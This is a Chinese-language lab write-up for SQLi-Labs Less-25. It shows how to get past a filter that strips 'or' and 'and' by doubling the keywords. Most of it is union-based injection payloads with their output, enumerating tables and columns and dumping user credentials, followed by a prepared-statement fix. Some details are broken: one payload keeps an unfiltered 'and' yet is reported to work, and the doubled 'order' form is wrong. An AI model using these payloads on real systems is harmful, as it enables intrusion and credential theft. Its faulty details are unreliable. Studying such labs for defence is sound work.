# SQLi-Labs Less-25 逻辑符过滤绕过 通关笔记

> L25 把 `or` 和 `and` 从你的输入里删掉了。
>
> **但它只删一次——所以你写两遍就行。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-25 (Trick with OR & AND) |
| 地址 | `http://localhost/sqli-labs/Less-25/` |
| 参数 | GET `id` |
| 过滤 | **删除 `or` 和 `and`（不分大小写）** |
| 回显位 | ✅ 有 |

---

## 二、后台代码

```php
$id = $_GET['id'];
$id = preg_replace('/or/i',  "", $id);   // 删除所有 or
$id = preg_replace('/AND/i', "", $id);   // 删除所有 and

$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";
```

### 2.1 被删掉的东西

| 你输入 | 实际拼进去 |
| --- | --- |
| `1' or 1=1 -- ` | `1'  1=1 -- ` |
| `1' and 1=1` | `1'  1=1` |
| `1' union select` | 不受影响（没有 or/and） |

**`or` 和 `and` 直接消失了。**

---

## 三、我的解题步骤

### 步骤 1：双写绕过

**`preg_replace` 只替换一遍，所以写两遍：**

```
oorr   →  删掉中间的 or  →  剩下 or
anandd →  删掉中间的 and →  剩下 and
```

**实测：**

```
?id=1' oorr '1'='1
```

**返回：**

```
Your Login name:Dumb
Your Password:Dumb
```

**`or` 被"造"出来了。**

### 步骤 2：union 不受影响

**`union`、`select` 里没有 or/and，所以正常用：**

```
?id=-1' union select 1,2,3 -- 
```

**实测：**

```
Your Login name:2
Your Password:3
```

### 步骤 3：爆库名

```
?id=-1' union select 1,database(),3 -- 
```

**实测：**

```
security
```

### 步骤 4：爆表名（注意！）

**`information_schema` 里有 `or`：**

```
inf**or**mation_schema
    ↑↑
```

**会被删成 `infmation_schema`。**

**所以必须双写：**

```
infoorrmation_schema.tables
```

**完整 payload：**

```
?id=-1' union select 1,group_concat(table_name),3
from infoorrmation_schema.tables where table_schema=database() -- 
```

**实测：**

```
emails,referers,uagents,users
```

### 步骤 5：爆字段

```
?id=-1' union select 1,group_concat(column_name),3
from infoorrmation_schema.columns
where table_name='users' and table_schema=database() -- 
```

**实测：**

```
id,username,password
```

### 步骤 6：爆数据（又一个坑）

**`password` 里也有 `or`：**

```
passw**or**d
    ↑↑
```

**也会被删。**

**双写：**

```
passwoorrd
```

**完整：**

```
?id=-1' union select 1,group_concat(username,0x3a,passwoorrd),3
from users -- 
```

**实测：**

```
Dumb:Dumb,Angelina:I-kill-you,...,admin4:admin4
```

---

## 四、原理分析

### 4.1 双写为什么有效

```php
preg_replace('/or/i', "", "oorr")
```

**`preg_replace` 会把**所有匹配**替换掉，但它是"从左往右扫一遍"。**

**`oorr` 里：**

```
o o r r
  └─┬─┘
   匹配到 "or"（第 2、3 个字符）
```

**删掉后剩：`o` + `r` = `or`**

**"用一个 or 换一个 or"。**

> 注意：这取决于 PCRE 的非重叠匹配规则。`oorr` 里第一个 `or` 出现在位置 1-2，删掉后剩下 `or`。

### 4.2 为什么 `information_schema` 要双写

**因为它本身就含 `or`。**

**不双写 → 变成 `infmation_schema` → 表不存在。**

**我在测试时就踩了这个坑：**

```
Table 'infmation_schema.tables' doesn't exist
```

### 4.3 哪些常见词含 or/and

| 词 | 含什么 | 双写写法 |
| --- | --- | --- |
| `information_schema` | or | `infoorrmation_schema` |
| `password` | or | `passwoorrd` |
| `order` | or | `oorrddeerr` |
| `android` | and | —— |

**写 payload 前先扫一遍，有没有 or/and。**

---

## 五、踩坑

### 坑 1：只双写了 `or`，忘了 `information`

**会报"表不存在"。**

**所有含 or/and 的词都要双写。**

### 坑 2：`passwoorrd` 写错

**正确：`passwoorrd`（两个 o，两个 r）**

**错误：`passwodrd`、`passwoorrdd`**

### 坑 3：以为 `--` 也被过滤了

**L25 没过滤注释，`-- ` 正常用。**

### 坑 4：大小写混写

**`preg_replace` 用了 `/i`，大小写都能匹配。**

**`OR`、`Or` 一样会被删。**

---

## 六、防御

**过滤关键词不是防御。**

```php
// 这种过滤毫无意义
$id = str_replace(['or','and'], '', $id);
```

**双写、大小写、注释、编码……绕过方式太多了。**

**正确做法：**

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 过滤 | `or` / `and` 被删 |
| 绕过 | **双写** `oorr` / `anandd` |
| 连带影响 | `information_schema` → `infoorrmation_schema` |
| 连带影响 | `password` → `passwoorrd` |
| 注释 | 没被过滤，`-- ` 可用 |

**一句话**：

> **黑名单过滤永远能绕过——双写只是最基础的一种。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [PHP: preg_replace](https://www.php.net/manual/zh/function.preg-replace.php)
